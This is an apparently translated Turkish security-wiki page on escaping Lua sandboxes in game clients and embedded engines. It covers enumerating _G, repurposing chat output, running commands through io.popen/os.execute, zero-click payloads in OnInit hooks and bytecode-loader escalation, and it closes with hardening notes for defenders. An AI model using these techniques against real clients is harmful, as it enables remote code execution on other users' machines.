# <span class="translation-source-anchor" id="bypass-lua-sandboxes-embedded-vms-game-clients"></span>Lua korumalı alanlarını aşma (gömülü VM'ler, oyun istemcileri)

{{#include ../../../banners/hacktricks-training.md}}

Bu sayfada uygulamalara (özellikle oyun istemcilerine, eklentilere veya uygulama içi betik motorlarına) gömülü Lua “korumalı alanlarını” listeleyip aşmaya yönelik pratik teknikler derlenmiştir. Birçok motor kısıtlı bir Lua ortamı sunar, ancak keyfî komut yürütülmesine, hatta bayt kodu yükleyicileri açıksa yerel bellek bozulmasına olanak tanıyan güçlü global değişkenleri erişilebilir bırakır.

Temel fikirler:
- VM'yi bilinmeyen bir ortam olarak ele alın: _G'yi listeleyin ve hangi tehlikeli temel işlevlere erişilebildiğini keşfedin.
- stdout/print engellendiğinde, sonuçları gözlemlemek için VM içindeki tüm UI/IPC kanallarını çıktı hedefi olarak kullanın.
- io/os açıksa, genellikle doğrudan komut yürütme olanağına sahip olursunuz (io.popen, os.execute).
- load/loadstring/loadfile açıksa, hazırlanmış Lua bayt kodunu yürütmek bazı sürümlerde bellek güvenliğini aşabilir (≤5.1 sürümlerinde doğrulayıcı aşılabilir; 5.2'de doğrulayıcı kaldırılmıştır) ve gelişmiş istismarlara olanak tanır.

## <span class="translation-source-anchor" id="enumerate-the-sandboxed-environment"></span>Korumalı alan ortamını listeleyin

- Erişilebilir tablo ve işlevleri envanterlemek için global ortamın dökümünü alın:

```lua
-- Minimal _G dumper for any Lua sandbox with some output primitive `out`
local function dump_globals(out)
  out("=== DUMPING _G ===")
  for k, v in pairs(_G) do
    out(tostring(k) .. " = " .. tostring(v))
  end
end
```

- print() yoksa VM içindeki kanalları başka amaçla kullanın. Örnek: ses çağrısından sonra sohbet çıktısının çalıştığı bir MMO konut betiği VM'sinde, aşağıdaki kod güvenilir bir çıktı işlevi oluşturur:<sup>[[1]](#references)</sup>

```lua
-- Build an output channel using in-game primitives
local function ButlerOut(label)
  -- Some engines require enabling an audio channel before speaking
  H.PlaySound(0, "r[1]") -- quirk: required before H.Say()
  return function(msg)
    H.Say(label or 1, msg)
  end
end

function OnMenu(menuNum)
  if menuNum ~= 3 then return end
  local out = ButlerOut(1)
  dump_globals(out)
end
```

Bu kalıbı hedefinize uyarlayın: dizeleri kabul eden tüm metin kutuları, bildirimler, günlük kaydediciler veya UI geri çağrıları keşif sırasında stdout görevi görebilir.

## <span class="translation-source-anchor" id="direct-command-execution-if-ioos-is-exposed"></span>io/os açıksa doğrudan komut yürütme

Korumalı alan hâlâ standart io veya os kitaplıklarını sunuyorsa, büyük olasılıkla doğrudan komut yürütebilirsiniz:

```lua
-- Windows example
io.popen("calc.exe")

-- Cross-platform variants depending on exposure
os.execute("/usr/bin/id")
io.popen("/bin/sh -c 'id'")
```

Notes:

- Yürütme istemci sürecinin içinde gerçekleşir; harici hata ayıklayıcıları engelleyen birçok anti-hile/anti-hata ayıklama katmanı, VM içinde süreç oluşturulmasını önleyemez.
- Şunları da kontrol edin: package.loadlib (herhangi bir DLL/.so dosyasını yükleme), yerel modüllerle require, LuaJIT'in ffi'si (varsa) ve debug kitaplığı (VM içindeki ayrıcalıkları yükseltebilir).

## <span class="translation-source-anchor" id="zero-click-triggers-via-auto-run-callbacks"></span>Otomatik çalıştırma geri çağrılarıyla sıfır tıklamalı tetikleme

Ana uygulama istemcilere betik gönderiyorsa ve VM otomatik çalıştırma kancaları (örn. OnInit/OnLoad/OnEnter) sunuyorsa, betik yüklenir yüklenmez fırsatçı biçimde sistemin ele geçirilmesi için yükünüzü bu kancalara yerleştirin:<sup>[[1]](#references)</sup>

```lua
function OnInit()
  io.popen("calc.exe") -- or any command
end
```

Betikler istemciye iletilip otomatik olarak yürütüldüğünde, eşdeğer tüm geri çağrılar (OnLoad, OnEnter vb.) bu tekniğe uyarlanabilir.

## <span class="translation-source-anchor" id="dangerous-primitives-to-hunt-during-recon"></span>Keşif sırasında aranacak tehlikeli temel işlevler

_G listelemesi sırasında özellikle şunları arayın:
- io, os: io.popen, os.execute, dosya G/Ç'si, ortam erişimi.
- load, loadstring, loadfile, dofile: kaynak kodu veya bayt kodu yürütür; güvenilmeyen bayt kodunun yüklenmesini destekler.
- package, package.loadlib, require: dinamik kitaplık yükleme ve modül yüzeyi.
- hata ayıklama: setfenv/getfenv (≤5.1), getupvalue/setupvalue, getinfo ve kancalar.
- Yalnızca LuaJIT: Yerel kodu doğrudan çağırmak için ffi.cdef, ffi.load.

Asgari kullanım örnekleri (erişilebiliyorsa):

Lua'nın yükleyici API'si sürümler arasında değişmiştir: Lua 5.1'de `load` bir okuyucu işlevinden, `loadstring` ise bir dizgeden okur; Lua 5.2'nin `load` işlevi bir dizgeyi veya okuyucu işlevini kabul eder ve eşdeğeri olan `loadstring` kullanımdan kaldırılmıştır.<sup>[[5]](#references)[[6]](#references)</sup>

```lua
-- Lua 5.2+ source loader; Lua 5.1 use loadstring("return 1+1")
local f = load("return 1+1")
print(f()) -- 2

-- Lua 5.1 string/bytecode loader
local bc = string.dump(function() return 0x1337 end)
local g = loadstring(bc) -- in 5.1 may run precompiled bytecode
print(g())

-- Load native library symbol (if allowed)
local mylib = package.loadlib("./libfoo.so", "luaopen_foo")
local foo = mylib()
```

## <span class="translation-source-anchor" id="optional-escalation-abusing-lua-bytecode-loaders"></span>İsteğe bağlı yükseltme: Lua bayt kodu yükleyicilerini kötüye kullanma

load/loadstring/loadfile erişilebilirken io/os kısıtlanmışsa, hazırlanmış Lua bayt kodunun çalıştırılması bellek ifşasına ve bozulma primitiflerine yol açabilir. Temel bilgiler:
- Lua ≤ 5.1, bilinen atlatma yöntemlerine sahip bir bayt kodu doğrulayıcısıyla birlikte sunulmuştur.<sup>[[4]](#references)</sup>
- Lua 5.2 doğrulayıcıyı tamamen kaldırmıştır (resmî yaklaşım: uygulamalar önceden derlenmiş parçaları reddetmelidir); bayt kodu yükleme yasaklanmamışsa bu, saldırı yüzeyini genişletir.<sup>[[2]](#references)[[3]](#references)</sup>
- İş akışları genellikle şöyledir: VM içi çıktı yoluyla işaretçileri sızdırmak, tür karışıklıkları oluşturmak için bayt kodu hazırlamak (ör. FORLOOP veya diğer işlem kodları çevresinde), ardından keyfî okuma/yazma ya da yerel kod yürütmeye geçmek.<sup>[[2]](#references)[[4]](#references)</sup>

Bu yol motora ve sürüme özgüdür ve tersine mühendislik gerektirir. Derinlemesine incelemeler, istismar primitifleri ve oyunlardaki örnek araçlar için kaynaklara bakın.

## <span class="translation-source-anchor" id="detection-and-hardening-notes-for-defenders"></span>Tespit ve sağlamlaştırma notları (savunmacılar için)

- Sunucu tarafı: kullanıcı betiklerini reddedin veya yeniden yazın; güvenli API'leri izin listesine alın; io, os, load/loadstring/loadfile/dofile, package.loadlib, debug ve ffi öğelerini kaldırın ya da boş bağlayın.
- İstemci tarafı: Lua'yı asgari bir _ENV ile çalıştırın, bayt kodu yüklemeyi yasaklayın, katı bir bayt kodu doğrulayıcısını veya imza denetimlerini yeniden devreye alın ve istemci sürecinin işlem oluşturmasını engelleyin.
- Telemetri: betik yüklemesinden kısa süre sonra gameclient → alt süreç oluşturulması durumunda uyarı verin; bunu arayüz/sohbet/betik olaylarıyla ilişkilendirin.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Bu Ev Perili: AION istemcisinde (Lua VM barındıran) on yıllık bir RCE](https://appsec.space/posts/aion-housing-exploit/)
- [2] [Bayt Kodunun Çözümlenmesi: Factorio'nun Lua Güvenlik Açıklarını Ortaya Çıkarmak](https://memorycorruption.net/posts/rce-lua-factorio/)
- [3] [lua-l (2009): Bayt kodu doğrulayıcısının kaldırılmasına ilişkin tartışma](https://web.archive.org/web/20230308193701/https://lua-users.org/lists/lua-l/2009-03/msg00039.html)
- [4] [Lua 5.1 bayt kodunu istismar etme (doğrulayıcı atlatmaları/notları içeren gist)](https://gist.github.com/ulidtko/51b8671260db79da64d193e41d7e7d16)
- [5] [Lua 5.1 Başvuru Kılavuzu](https://www.lua.org/manual/5.1/manual.html#pdf-loadstring)
- [6] [Lua 5.2 Başvuru Kılavuzu](https://www.lua.org/manual/5.2/manual.html#pdf-load)

{{#include ../../../banners/hacktricks-training.md}}
